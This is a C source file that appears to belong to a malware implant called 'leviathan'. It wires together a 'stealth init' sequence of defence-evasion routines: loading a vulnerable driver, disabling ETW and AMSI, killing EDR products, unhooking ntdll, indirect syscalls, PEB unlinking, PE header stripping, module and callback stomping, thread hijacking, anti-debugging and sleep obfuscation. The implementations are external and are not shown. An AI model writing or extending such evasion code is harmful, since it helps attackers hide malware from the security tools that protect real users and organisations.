#include "../include/leviathan.h"
/* 5GEN stealth init — wiring order from stealth_5gen_plan.h */
extern u64  lv_stealth5_byovd_load(void);
extern void* lv_stealth5_relocate_ntdll(void);
extern void* lv_stealth5_indirect_syscall(const char*);
extern void  lv_stealth5_env_key(u8[32]);
extern void  lv_stealth5_anti_debug_ti(void);
extern void  lv_stealth5_peb_unlink(const char*);
extern void  lv_stealth5_header_strip(void*);
extern void  lv_stealth5_hw_bp_set(DWORD,void*,u8,void(*)(void*,CONTEXT*));
extern void  lv_stealth5_ob_register(u64,u64);
extern void  lv_stealth5_cfg_legalize(void*,size_t);
extern void  lv_stealth5_eh_arm(void*,void*);
extern void* lv_stealth5_module_stomp(void*,size_t);
extern void  lv_stealth5_callback_stomp(void*);
extern void  lv_stealth5_pool_party(void(*)(void*),void*);
extern void  lv_stealth5_timer_sleep(u8*,size_t,u32);
extern void  lv_stealth5_thread_hijack(DWORD,void(*)(void*),void*);
extern u32   lv_stealth5_circadian_next(void);
extern void  lv_stealth5_lullaby_arm(u32);
extern void  lv_stealth5_rdtsc_calibrate(void);
extern void  lv_stealth5_purge_cold(void);

void lv_stealth_init(void){
    /* legacy 1st-gen path retained for fallback */
    lv_bypass_etw();lv_bypass_amsi();lv_kill_edr();lv_dll_unhook();lv_pe_spoof();lv_stack_spoof();
}
void lv_stealth5_init(void){
    u64 drv=lv_stealth5_byovd_load();
    void*clean=lv_stealth5_relocate_ntdll();
    if(clean)lv_stealth5_indirect_syscall("NtAllocateVirtualMemory");
    u8 key[32];lv_stealth5_env_key(key);
    lv_stealth5_anti_debug_ti();
    char self[256];GetModuleFileNameA(0,self,256);char*bn=strrchr(self,'\\');bn=bn?bn+1:self;
    lv_stealth5_peb_unlink(bn);
    lv_stealth5_header_strip(GetModuleHandleA(0));
    lv_stealth5_ob_register(0,0);
    lv_stealth5_cfg_legalize(0,0x1000);
    lv_stealth5_eh_arm(0,0);
    lv_stealth5_rdtsc_calibrate();
    lv_stealth5_lullaby_arm(15000);
}
